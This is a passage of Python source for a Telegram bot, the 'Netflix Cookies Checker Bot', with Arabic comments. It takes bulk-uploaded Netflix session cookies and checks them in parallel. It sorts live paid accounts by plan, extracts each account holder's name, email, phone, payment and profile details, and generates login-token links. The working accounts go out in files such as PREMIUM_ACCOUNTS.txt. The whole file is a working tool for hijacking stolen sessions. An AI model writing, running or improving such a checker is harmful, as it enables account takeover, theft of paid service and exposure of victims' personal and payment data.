    if "hold" in status_l or "pastdue" in status_l or "past due" in status_l: return None
    if "expired" in status_l: return None
    if not is_paid: return None
    
    details = ["ACCOUNT DETAILS", "-" * 40, f"👤 Name: {info.get('name', 'Unknown')}"]
    email = info.get('email')
    if email and email not in ['Unknown', 'None']: details.append(f"📧 Email: {email}")
    country = info.get('country', 'Unknown')
    flag = country_to_flag(country)
    details.append(f"🌍 Country: {country} {flag}")
    if info.get('language'): details.append(f"🔤 Language: {info.get('language')}")
    details.append(f"📦 Plan: {plan_display}")
    quality = format_quality(info)
    if quality: details.append(f"🎞️ Video Quality: {quality}")
    price_text = format_price(info)
    if price_text: details.append(f"💰 Price: {price_text}")
    
    account_status = info.get('status', 'Active')
    status_icon = {"Active": "🟢", "Expired": "🔴", "Cancelled": "🟠", "On Hold": "🟡", "Hold": "🟡", "Past Due": "🔴"}.get(account_status, "⚪")
    details.append(f"{status_icon} Account Status: {account_status}")
    
    member_since = info.get('memberSince')
    if member_since:
        formatted = format_member_since(member_since)
        if formatted != 'Unknown': details.append(f"📅 Member Since: {formatted}")
    next_billing = info.get('nextBilling')
    if next_billing:
        formatted_billing = format_date(next_billing)
        if formatted_billing != 'Unknown': details.append(f"⏳ Expiry Date: {formatted_billing}")
    cancel_date = info.get('cancellationDate')
    if cancel_date:
        formatted_cancel = format_date(cancel_date)
        if formatted_cancel != 'Unknown': details.append(f"🛑 Cancels On: {formatted_cancel}")
    
    if info.get('payment'): details.append(f"💳 Payment: {info.get('payment')}")
    if info.get('phone'): details.append(f"📱 Phone: {info.get('phone')}")
    if info.get('streams'): details.append(f"📺 Streams: {info.get('streams')}")
    if info.get('max_downloads'): details.append(f"📥 Download Devices: {info.get('max_downloads')}")
    if info.get('ads'): details.append(f"📢 Ads: {info.get('ads')}")
    
    details.append(f"⏸️ Hold Status: {info.get('hold', 'No')}")
    details.append(f"👥 Extra Member: {info.get('extra_member', 'No')}")
    details.append(f"✅ Email Verified: {info.get('email_verified', 'No')}")
    
    details.extend(["", "PROFILES", "-" * 40])
    if info.get('profiles_count') and info.get('profiles_count') > 0:
        details.append(f"👥 Total Profiles: {info.get('profiles_count')}")
        details.append(f"📝 Profiles List: {info.get('profiles_list', 'Unknown')}")
    else: details.append("No profiles found")
    
    details.extend(["", "NFTOKEN LOGIN LINKS", "-" * 40])
    details.append(f"PC Login:\n{pc_link}" if pc_link else "PC Login: FAILED - Could not generate token")
    return "\n".join(details)

# ======================== BOT LOGIC ========================
checking = False
results = {}
total_accounts = 0
processed = 0
chat_id = None
msg_id = None
stop_flag = False
scan_task = None

# ==== تحديث شريط التقدم: مش كل حساب! (تليجرام بيحدد معدل تعديل الرسائل) ====
PROGRESS_INTERVAL = 2.0   # أقل مدة بين تحديثين (ثانية)
_last_progress_ts = 0.0
_progress_busy = False

async def update_progress(context, force=False):
    global processed, total_accounts, chat_id, msg_id, checking, stop_flag, _last_progress_ts, _progress_busy
    if not checking or not chat_id or stop_flag: return
    now = time.time()
    if not force:
        if _progress_busy: return
        if (now - _last_progress_ts) < PROGRESS_INTERVAL: return
    _last_progress_ts = now
    percent = int((processed / total_accounts) * 100) if total_accounts > 0 else 0
    bar = "█" * int(20 * processed / total_accounts) + "░" * (20 - int(20 * processed / total_accounts)) if total_accounts > 0 else ""
    remaining = max(0, total_accounts - processed)
    
    premium = sum(1 for r in results.values() if r.get("plan_key") == "premium")
    standard = sum(1 for r in results.values() if r.get("plan_key") in ["standard", "standard_with_ads"])
    basic = sum(1 for r in results.values() if r.get("plan_key") == "basic")
    mobile = sum(1 for r in results.values() if r.get("plan_key") == "mobile")
    hold = sum(1 for r in results.values() if r.get("plan_key") == "hold")
    expired = sum(1 for r in results.values() if r.get("plan_key") == "expired")
    invalid = sum(1 for r in results.values() if r.get("plan_key") == "invalid")
    active = sum(1 for r in results.values() if r.get("account_status") == "Active")
    
    text = (
        f"🎬 Netflix Scanner\n\n"
        f"📦 Cookies : {total_accounts}\n"
        f"⚡ Workers : {SCAN_WORKERS}\n"
        f"🧭 Mode : Full Info\n\n"
        f"📊 Progress\n"
        f"├ 🧮 Done : {processed}/{total_accounts}\n"
        f"└ ⏳ Left : {remaining}\n\n"
        f"💎 Premium : {premium}\n"
        f"📺 Standard : {standard}\n"
        f"🔰 Basic : {basic}\n"
        f"📱 Mobile : {mobile}\n"
        f"🟡 Hold : {hold}\n"
        f"🔴 Expired : {expired}\n"
        f"❌ Invalid : {invalid}\n\n"
        f"🛡️ Active : {active} • Hold : {hold} • Expired : {expired}\n\n"
        f"{bar} {percent}%\n\n"
        f"⚠️ /cancel to stop this task"
    )
    _progress_busy = True
    try: await context.bot.edit_message_text(text, chat_id=chat_id, message_id=msg_id)
    except Exception: pass
    finally: _progress_busy = False

async def send_partial_results(context, chat_id_param, reason="cancelled"):
    global results, total_accounts, processed
    if not results: return
    premium = sum(1 for r in results.values() if r.get("plan_key") == "premium")
    standard = sum(1 for r in results.values() if r.get("plan_key") in ["standard", "standard_with_ads"])
    basic = sum(1 for r in results.values() if r.get("plan_key") == "basic")
    mobile = sum(1 for r in results.values() if r.get("plan_key") == "mobile")
    hold = sum(1 for r in results.values() if r.get("plan_key") == "hold")
    expired = sum(1 for r in results.values() if r.get("plan_key") == "expired")
    invalid = sum(1 for r in results.values() if r.get("plan_key") == "invalid")
    valid = premium + standard + basic + mobile
    result_text = f"🛑 Task Cancelled\n\n📊 Valid Paid: {valid}\n├─ 💎 Premium: {premium}\n├─ 📺 Standard: {standard}\n├─ 🔰 Basic: {basic}\n├─ 📱 Mobile: {mobile}\n├─ 🟡 Hold: {hold}\n├─ 🔴 Expired: {expired}\n└─ ❌ Invalid: {invalid}"
    await context.bot.send_message(chat_id_param, result_text)
    
    plan_files = {"premium": "PREMIUM_ACCOUNTS.txt", "standard": "STANDARD_ACCOUNTS.txt", "standard_with_ads": "STANDARD_WITH_ADS_ACCOUNTS.txt", "basic": "BASIC_ACCOUNTS.txt", "mobile": "MOBILE_ACCOUNTS.txt"}
    for plan_key, out_filename in plan_files.items():
        plan_results = [
            (n, d) for n, d in results.items()
            if d.get("plan_key") == plan_key
            and "hold" not in (d.get("account_status") or "").lower()
            and "past due" not in (d.get("account_status") or "").lower()
            and "pastdue" not in (d.get("account_status") or "").lower()
        ]
        if not plan_results: continue
        content = f"🎬 NETFLIX ACCOUNTS - {plan_key.upper()}\n{'=' * 50}\n\n"
        for _, data in plan_results: content += f"{data.get('details', 'No details')}\n\n{'-' * 40}\n\n"
        try: await context.bot.send_document(chat_id=chat_id_param, document=BytesIO(content.encode("utf-8", errors="ignore")), filename=out_filename)
        except Exception as e: print(f"[ERROR] Failed to send {out_filename}: {e}")

# ======================== DUPLICATE SKIPPING ========================
SKIP_DUPLICATE_ACCOUNTS = True

def _account_identity(acc):
    ck = acc.get("cookies") or {}
    nid = (ck.get("NetflixId") or "").strip()
    if nid:
        return "nid:" + nid
    return "ck:" + ";".join(f"{k}={v}" for k, v in sorted(ck.items()))

def dedupe_accounts(accounts):
    """يشيل الحسابات المكررة (نفس NetflixId) — يوفّر وقت كبير في الملفات الكبيرة"""
    if not SKIP_DUPLICATE_ACCOUNTS:
        return accounts, 0
    seen, out = set(), []
    for acc in accounts:
        key = _account_identity(acc)
        if key in seen:
            continue
        seen.add(key)
        out.append(acc)
    return out, len(accounts) - len(out)

async def run_scan(context, chat_id_param, all_accounts, is_text_mode=False):
    global checking, results, total_accounts, processed, stop_flag, msg_id
    start_time = time.time()
    msg = await context.bot.send_message(chat_id_param, "🎬 Preparing scan...")
    msg_id = msg.message_id

    # ===== تسريع: جلب متوازي (نافذة منزلقة) — دالة الفحص نفسها متلمستش =====
    from concurrent.futures import ThreadPoolExecutor
    _workers = max(1, int(SCAN_WORKERS))
    _executor = ThreadPoolExecutor(max_workers=_workers) if _workers > 1 else None
    # بول منفصل للمهام المساعدة (nftoken + بوابة البروفايلات) — عشان تشتغل بالتوازي
    # (البول المنفصل مهم: لو استخدمنا نفس بول الفحص هيحصل deadlock لأن كل العمال هيكونوا مستنيين)
    _aux_executor = ThreadPoolExecutor(max_workers=max(3, _workers))
    _pending = {}
    _install_capture_hook()   # نستغل صفحة الحساب اللي الفحص جابها بدل طلبها تاني

    def _job(cookies_):
        try: _take_captured_html()   # تنظيف أي التقاط قديم في نفس المسار
        except Exception: pass
        _info, _err = get_account_info(cookies_)
        if _info and not _err:
            # رابط الدخول محتاج NetflixId بس → نبدأه فورًا يشتغل بالتوازي مع الإثراء
            _tok_fut = None
            try:
                _pk, _pd, _paid = determine_plan(_info)
                _nid = cookies_.get("NetflixId")
                if TOKEN_PARALLEL and _paid and _nid:
                    _tok_fut = _aux_executor.submit(create_nftoken_link, _nid)
            except Exception:
                pass
            # صفحة الحساب اللي الفحص جابها فيها كل البروفايلات (__typename: Profile)
            # → استخراج محلي بدون أي طلب شبكة. لو مش موجودة (نادر) → enrich_profiles
            # بيجرّب صفحة البوابة مرة واحدة كاحتياطي (نفس السلوك القديم للحالات الغريبة).
            _html = None
            _preloaded = None
            try:
                _html = _take_captured_html()
                _preloaded = profiles_from_membership_html(_html)
            except Exception:
                _preloaded = None
            try:
                _info = enrich_account(_info, cookies_, html_text=_html, preloaded=_preloaded)
            except Exception: pass
            # نستلم رابط الدخول اللي اتعمل بالتوازي (لو بدأنا واحد)
            # لو مش paid: منسيبهوش في info عشان الحلقة الرئيسية تتصرف زي الأول
            if _tok_fut is not None:
                try:
                    _info["_nftoken"] = _tok_fut.result()
                except Exception:
                    _info["_nftoken"] = None
        return _info, _err

    def _submit(i):
        if _executor and 0 <= i < len(all_accounts) and i not in _pending:
            try: _pending[i] = _executor.submit(_job, all_accounts[i]["cookies"])
            except Exception: pass

    async def _take(i, cookies_):
        if not _executor:
            return await asyncio.to_thread(_job, cookies_)
        fut = _pending.pop(i, None)
        if fut is None:
            return await asyncio.to_thread(_job, cookies_)
        try:
            return await asyncio.wrap_future(fut)
        except Exception as e:
            return None, f"fetch error: {e}"

    for _i in range(min(_workers, len(all_accounts))):
        _submit(_i)

    for idx, account in enumerate(all_accounts):
        if stop_flag: break
        processed = idx + 1
        await update_progress(context)
        if stop_flag: break
        
        cookies = account["cookies"]
        source = account.get("source", "text_message")
        netflix_id = cookies.get("NetflixId")
        
        _submit(idx + _workers)
        info, error = await _take(idx, cookies)
        
        if stop_flag:
            if info and not error:
                plan_key, plan_display, is_paid = determine_plan(info)
                status_l = (info.get("status") or "").lower()
                if "hold" in status_l or "pastdue" in status_l: plan_key, plan_display = "hold", "Hold"
                elif "expired" in status_l: plan_key, plan_display = "expired", "Expired"
                elif "cancelled" in status_l: plan_key, plan_display = "cancelled", "Cancelled"
                
                _tok = (info.get("_nftoken") if "_nftoken" in info else create_nftoken_link(netflix_id)) if is_paid and netflix_id else None
                pc_link = create_pc_link(_tok) if _tok else None
                mobile_link = create_mobile_link(_tok) if _tok else None
                
                if is_text_mode:
                    details, keyboard = format_account_details_for_chat(info, pc_link, mobile_link)
                    results[f"{source}_acc_{idx+1}"] = {"plan_key": plan_key, "plan": plan_display, "details": details, "keyboard": keyboard, "account_status": info.get('status', 'Active')}
                else:
                    details = format_account_details_for_file(info, pc_link)
                    results[f"{source}_acc_{idx+1}"] = {"plan_key": plan_key, "plan": plan_display, "details": details, "account_status": info.get('status', 'Active')}
            break

        if error or not info:
            results[f"{source}_acc_{idx+1}"] = {"plan_key": "invalid", "plan": "Invalid", "details": f"❌ Error: {error or 'Unknown'}", "account_status": "Invalid"}
            continue
            
        plan_key, plan_display, is_paid = determine_plan(info)
        status_l = (info.get("status") or "").lower()
        if "hold" in status_l or "pastdue" in status_l: plan_key, plan_display = "hold", "Hold"
        elif "expired" in status_l: plan_key, plan_display = "expired", "Expired"
        elif "cancelled" in status_l: plan_key, plan_display = "cancelled", "Cancelled"

        _tok = (info.get("_nftoken") if "_nftoken" in info else create_nftoken_link(netflix_id)) if is_paid and netflix_id else None
        pc_link = create_pc_link(_tok) if _tok else None
        mobile_link = create_mobile_link(_tok) if _tok else None

        if is_text_mode:
            details, keyboard = format_account_details_for_chat(info, pc_link, mobile_link)
            if not details: details = f"🟡 Account Status: {info.get('status', 'Unknown')}\n👤 Name: {info.get('name', 'Unknown')}"
            results[f"{source}_acc_{idx+1}"] = {"plan_key": plan_key, "plan": plan_display, "details": details, "keyboard": keyboard, "account_status": info.get('status', 'Active')}
        else:
            details = format_account_details_for_file(info, pc_link)
            if not details: details = f"🟡 Account Status: {info.get('status', 'Unknown')}\n👤 Name: {info.get('name', 'Unknown')}"
            results[f"{source}_acc_{idx+1}"] = {"plan_key": plan_key, "plan": plan_display, "details": details, "account_status": info.get('status', 'Active')}

        await asyncio.sleep(0)   # نعطي فرصة للحلقة الرئيسية (بدون تأخير حقيقي)

    if _executor is not None:
        try: _executor.shutdown(wait=False)
        except Exception: pass
    try: _aux_executor.shutdown(wait=False)
    except Exception: pass
    checking = False
    try: await context.bot.delete_message(chat_id=chat_id_param, message_id=msg_id)
    except: pass

    if stop_flag:
        await send_partial_results(context, chat_id_param)
        if is_text_mode:
            for _, data in results.items():
                if data.get("plan_key") != "invalid" and data.get('details'):
                    try:
                        if data.get('keyboard'): await context.bot.send_message(chat_id_param, data['details'], reply_markup=data['keyboard'])
                        else: await context.bot.send_message(chat_id_param, data['details'])
                    except: pass
        return

    elapsed = time.time() - start_time
    premium = sum(1 for r in results.values() if r.get("plan_key") == "premium")
    standard = sum(1 for r in results.values() if r.get("plan_key") in ["standard", "standard_with_ads"])
    basic = sum(1 for r in results.values() if r.get("plan_key") == "basic")
    mobile = sum(1 for r in results.values() if r.get("plan_key") == "mobile")
    hold = sum(1 for r in results.values() if r.get("plan_key") == "hold")
    expired = sum(1 for r in results.values() if r.get("plan_key") == "expired")
    cancelled = sum(1 for r in results.values() if r.get("plan_key") == "cancelled")
    invalid = sum(1 for r in results.values() if r.get("plan_key") == "invalid")
    valid = premium + standard + basic + mobile + hold + expired + cancelled

    result_text = (
        f"✅ Scan Complete\n\n"
        f"📊 Final Statistics\n"
        f"├ 📁 Total : {total_accounts}\n"
        f"├ ✅ Valid : {valid}\n"
        f"├ 💎 Premium : {premium}\n"
        f"├ 📺 Standard : {standard}\n"
        f"├ 🔰 Basic : {basic}\n"
        f"├ 📱 Mobile : {mobile}\n"
        f"├ 🟡 Hold : {hold}\n"
        f"├ 🔴 Expired : {expired}\n"
        f"├ 🟠 Cancelled : {cancelled}\n"
        f"└ ❌ Invalid : {invalid}\n\n"
        f"⏱ Time : {elapsed:.2f}s\n"
        f"🚀 Speed : {valid/elapsed if elapsed>0 else 0:.2f} acc/s"
    )
    await context.bot.send_message(chat_id_param, result_text)

    if is_text_mode:
        if valid > 0:
            for _, data in results.items():
                if data.get("plan_key") != "invalid" and data.get('details'):
                    try:
                        if data.get('keyboard'): await context.bot.send_message(chat_id_param, data['details'], reply_markup=data['keyboard'])
                        else: await context.bot.send_message(chat_id_param, data['details'])
                    except: pass
        else: await context.bot.send_message(chat_id_param, "⚠️ No valid paid accounts found!")
        if invalid > 0: await context.bot.send_message(chat_id_param, f"⚠️ Invalid/Free: {invalid}\n(These were skipped)")
    else:
        plan_files = {"premium": "PREMIUM_ACCOUNTS.txt", "standard": "STANDARD_ACCOUNTS.txt", "standard_with_ads": "STANDARD_WITH_ADS_ACCOUNTS.txt", "basic": "BASIC_ACCOUNTS.txt", "mobile": "MOBILE_ACCOUNTS.txt"}
        for plan_key, out_filename in plan_files.items():
            # حماية صريحة: أي حساب Hold / Past Due مايتحملش في ملفات النتائج نهائيًا
            plan_results = [
                (n, d) for n, d in results.items()
                if d.get("plan_key") == plan_key
                and "hold" not in (d.get("account_status") or "").lower()
                and "past due" not in (d.get("account_status") or "").lower()
                and "pastdue" not in (d.get("account_status") or "").lower()
            ]
            if not plan_results: continue
            content = f"🎬 NETFLIX ACCOUNTS - {plan_key.upper()}\n{'=' * 50}\n\n"
            for _, data in plan_results: content += f"{data.get('details', 'No details')}\n\n{'-' * 40}\n\n"
            try: await context.bot.send_document(chat_id=chat_id_param, document=BytesIO(content.encode("utf-8", errors="ignore")), filename=out_filename)
            except Exception as e: print(f"[ERROR] Failed to send {out_filename}: {e}")
        if valid == 0: await context.bot.send_message(chat_id_param, "⚠️ No valid paid accounts found!")

# ======================== COMMANDS ========================
async def start(update: Update, context: ContextTypes.DEFAULT_TYPE):
    user_name = update.effective_user.first_name or "User"
    await update.message.reply_text(
        f"🎬 Netflix Cookies Checker Bot\n"
        f"👨‍💻 Developer: Eyad 🐼\n\n"
        f"✨ Welcome, {user_name}! ✨\n\n"
        f"📌 WHAT I DO\n"
        f"   ├─ 🔍 Verify Netflix cookies\n"
        f"   └─ 📦 Extract premium account details\n\n"
        f"📖 HOW TO USE\n"
        f"   1️⃣ Export cookies (.txt or .json)\n"
        f"   2️⃣ Send files directly (single or ZIP)\n"
        f"   3️⃣ Or paste cookies as a text message 📝\n\n"
        f"⚙️ COMMANDS\n"
        f"   ├─ /start → Show menu\n"
        f"   ├─ /help → Instructions\n"
        f"   ├─ /stats → Statistics\n"
        f"   └─ /cancel → Stop task\n\n"
        f"📁 Send cookies file or paste cookies text to start"
    )

async def help_cmd(update: Update, context: ContextTypes.DEFAULT_TYPE):
    await update.message.reply_text("📖 HOW TO USE:\n\nطريقة 1 - إرسال ملف:\n   1️⃣ Export Netflix cookies using browser extension\n   2️⃣ Save as .txt format\n   3️⃣ Send file directly to bot\n\nطريقة 2 - إرسال نص:\n   1️⃣ انسخ الكوكيز بأي شكل\n   2️⃣ الصق النص في الشات وأرسله\n   3️⃣ البوت سيتعرف عليه تلقائياً\n\n📁 Supported formats:\n   ├─ .txt (Netscape format)\n   ├─ .json (JSON format)\n   ├─ .zip (Archive)\n   └─ Direct text message ✨\n\n⚙️ Commands:\n   ├─ /start - Main menu\n   ├─ /help - This help\n   ├─ /stats - Statistics\n   └─ /cancel - Stop current task")

async def stats_cmd(update: Update, context: ContextTypes.DEFAULT_TYPE):
    global total_accounts, results
    if total_accounts == 0: return await update.message.reply_text("📭 No statistics available.\nSend me some cookies files first!")
    premium = sum(1 for r in results.values() if r.get("plan_key") == "premium")
    standard = sum(1 for r in results.values() if r.get("plan_key") in ["standard", "standard_with_ads"])
    basic = sum(1 for r in results.values() if r.get("plan_key") == "basic")
    mobile = sum(1 for r in results.values() if r.get("plan_key") == "mobile")
    hold = sum(1 for r in results.values() if r.get("plan_key") == "hold")
    expired = sum(1 for r in results.values() if r.get("plan_key") == "expired")
    cancelled = sum(1 for r in results.values() if r.get("plan_key") == "cancelled")
    invalid = sum(1 for r in results.values() if r.get("plan_key") == "invalid")
    valid = premium + standard + basic + mobile + hold + expired + cancelled
    await update.message.reply_text(f"📊 Statistics:\n\n📁 Total Accounts: {total_accounts}\n✅ Valid Paid Accounts: {valid}\n   ├─ 💎 Premium: {premium}\n   ├─ 📺 Standard: {standard}\n   ├─ 🔰 Basic: {basic}\n   ├─ 📱 Mobile: {mobile}\n   ├─ 🟡 Hold: {hold}\n   ├─ 🔴 Expired: {expired}\n   ├─ 🟠 Cancelled: {cancelled}\n   └─ ❌ Invalid/Free: {invalid}")

async def cancel_cmd(update: Update, context: ContextTypes.DEFAULT_TYPE):
    global checking, stop_flag
    if checking: stop_flag = True; await update.message.reply_text("🛑 Cancelling task... Please wait.")
    else: await update.message.reply_text("⚠️ No active task to cancel.")

def _extract_accounts_from_bytes(file_bytes, ext, filename):
    """تحليل محتوى الملف (txt/json/zip) — بيتنفذ في مسار منفصل"""
    all_accounts = []
    if ext == ".zip":
        try:
            with zipfile.ZipFile(BytesIO(file_bytes)) as zf:
                for name in zf.namelist():
                    if name.lower().endswith((".txt", ".json")):
                        with zf.open(name) as f:
                            for acc in extract_all_cookies_from_file(f.read().decode("utf-8", errors="ignore")):
                                acc["source"] = name
                                all_accounts.append(acc)
        except Exception as e:
            return [], str(e)[:50]
    else:
        for acc in extract_all_cookies_from_file(file_bytes.decode("utf-8", errors="ignore")):
            acc["source"] = filename
            all_accounts.append(acc)
    return all_accounts, None

async def handle_file(update: Update, context: ContextTypes.DEFAULT_TYPE):
    global checking, results, total_accounts, processed, chat_id, stop_flag, scan_task
    if checking: return await update.message.reply_text("⚠️ A scan is already running!\nPlease wait or use /cancel to stop.")
    
    doc = update.message.document
    if not doc: return
    filename = doc.file_name
    ext = os.path.splitext(filename)[1].lower()
    if ext not in [".txt", ".json", ".zip"]: return await update.message.reply_text(f"❌ Unsupported format: {ext}\n\nSupported: .txt , .json , .zip")

    _t0 = time.time()
    # مش بنستنى رسالة "Received" — كل نداء لتليجرام بياخد وقت، فبنبعتها في الخلفية
    try: asyncio.create_task(update.message.reply_text(f"📥 Received: {filename}\n\n🔄 Extracting accounts..."))
    except Exception: pass

    file = await context.bot.get_file(doc.file_id)
    _t_get = time.time() - _t0
    file_bytes = await file.download_as_bytearray()
    _t_dl = time.time() - _t0 - _t_get

    # التحليل في مسار منفصل عشان البوت يفضل مستجيب
    loop = asyncio.get_running_loop()
    all_accounts, _err = await loop.run_in_executor(None, _extract_accounts_from_bytes, bytes(file_bytes), ext, filename)
    _t_parse = time.time() - _t0 - _t_get - _t_dl
    print(f"[FILE] {filename} | get_file {_t_get:.2f}s | download {_t_dl:.2f}s ({len(file_bytes)/1024:.0f} KB) | parse {_t_parse:.2f}s | {len(all_accounts or [])} accounts")
    if _err: return await update.message.reply_text(f"❌ Failed to extract ZIP: {_err}")

    if not all_accounts: return await update.message.reply_text("❌ No valid cookies found in file!")

    all_accounts, skipped = dedupe_accounts(all_accounts)
    if not all_accounts: return await update.message.reply_text("❌ No valid cookies found in file!")

    total_accounts = len(all_accounts)
    dup_note = f"\n♻️ Skipped {skipped} duplicate account(s)" if skipped else ""
    await update.message.reply_text(f"✅ Found {total_accounts} accounts in file{dup_note}\n\n🚀 Starting scan...")
    checking, stop_flag, results, processed, chat_id = True, False, {}, 0, update.effective_chat.id
    scan_task = asyncio.create_task(run_scan(context, chat_id, all_accounts, is_text_mode=False))

async def handle_text_cookies(update: Update, context: ContextTypes.DEFAULT_TYPE):
    global checking, results, total_accounts, processed, chat_id, stop_flag, scan_task
    if checking: return await update.message.reply_text("⚠️ A scan is already running!\nPlease wait or use /cancel to stop.")
    
    text = update.message.text.strip()
    if text.startswith('/') or 'NetflixId' not in text: return

    await update.message.reply_text("🔍 Detected cookies in your message!\n\n🔄 Extracting accounts...")
    all_accounts = extract_all_cookies_from_file(text)
    if not all_accounts: return await update.message.reply_text("❌ No valid cookies found in your message!")

    all_accounts, skipped = dedupe_accounts(all_accounts)
    if not all_accounts: return await update.message.reply_text("❌ No valid cookies found in your message!")

    total_accounts = len(all_accounts)
    dup_note = f"\n♻️ Skipped {skipped} duplicate account(s)" if skipped else ""
    await update.message.reply_text(f"✅ Found {total_accounts} account(s){dup_note}\n\n🚀 Starting scan...")
    checking, stop_flag, results, processed, chat_id = True, False, {}, 0, update.effective_chat.id
    scan_task = asyncio.create_task(run_scan(context, chat_id, all_accounts, is_text_mode=True))

async def probe_cmd(update: Update, context: ContextTypes.DEFAULT_TYPE):
    raw = (update.message.text or "")
    raw = raw[len("/probe"):].strip()
    if not raw:
        return await update.message.reply_text(
            "🔬 ابعت الأمر ومعاه الكوكيز في نفس الرسالة:\n\n"
            "/probe NetflixId=xxx; SecureNetflixId=yyy"
        )
    accounts = extract_all_cookies_from_file(raw)
    if not accounts:
        return await update.message.reply_text("❌ مفيش كوكيز صالحة في الرسالة")
    cookies = accounts[0]["cookies"]
    await update.message.reply_text(f"🔬 جاري فحص الحساب بـ {len(PROBE_URLS) + 2} أسلوب... (استغرق ~20 ثانية)")
    loop = asyncio.get_running_loop()
    try:
        report = await loop.run_in_executor(None, build_profile_report, cookies)
    except Exception as e:
        return await update.message.reply_text(f"❌ خطأ في التشخيص: {str(e)[:200]}")
    for i in range(0, len(report), 3500):
        await update.message.reply_text(report[i:i + 3500])

# ======================== Main ========================
def main():
    # مهل أطول: الافتراضي في PTB قصير جدًا وبيخلي تنزيل الملفات الكبيرة يعلق أو يعيد المحاولة
    app = (Application.builder()
           .token(BOT_TOKEN)
           .connect_timeout(30.0)
           .read_timeout(30.0)
           .write_timeout(30.0)
           .pool_timeout(30.0)
           .build())
    app.add_handler(CommandHandler("start", start))
    app.add_handler(CommandHandler("help", help_cmd))
    app.add_handler(CommandHandler("stats", stats_cmd))
    app.add_handler(CommandHandler("cancel", cancel_cmd))
    app.add_handler(MessageHandler(filters.Regex(r"^/probe"), probe_cmd))
    app.add_handler(MessageHandler(filters.Document.ALL, handle_file))
    app.add_handler(MessageHandler(filters.TEXT & ~filters.COMMAND, handle_text_cookies))
    print("=" * 50)
    print("✅ Netflix Checker Bot is running...")
    print("=" * 50)
    app.run_polling(allowed_updates=Update.ALL_TYPES)

if __name__ == "__main__":
    main()
